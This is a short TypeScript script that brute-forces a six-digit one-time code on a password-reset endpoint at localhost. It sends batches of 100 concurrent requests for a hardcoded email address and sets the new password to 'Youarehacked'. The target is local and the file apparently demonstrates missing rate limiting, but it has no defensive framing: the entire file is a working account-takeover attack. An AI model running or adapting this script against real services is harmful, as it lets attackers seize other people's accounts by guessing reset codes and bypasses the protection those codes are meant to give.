import axios from "axios";

async function sendRequest(otp: string) {
  let data = JSON.stringify({
    "email": "anchal@gmail.com",
    "otp": otp,
    "newPassword": "Youarehacked"
  });

  let config = {
    method: 'post',
    maxBodyLength: Infinity,
    url: 'http://localhost:3000/reset-password',
    headers: { 
      'Content-Type': 'application/json'
    },
    data : data
  };

  try {
    await axios.request(config)
    console.log("done for " + otp);
  } catch(e: any) {
    console.error(e.response?.status, e.response?.data);
  }
}

async function main() {
  for (let i = 999899; i >= 0; i-=100) {
    const promises = [];
    console.log("here for " + i);
    for (let j = 0; j < 100; j++) {
      promises.push(sendRequest(`${i + j}`))
    }
    // console.log(promises)
    await Promise.all(promises);
    console.log("done batch")
  }
}

main()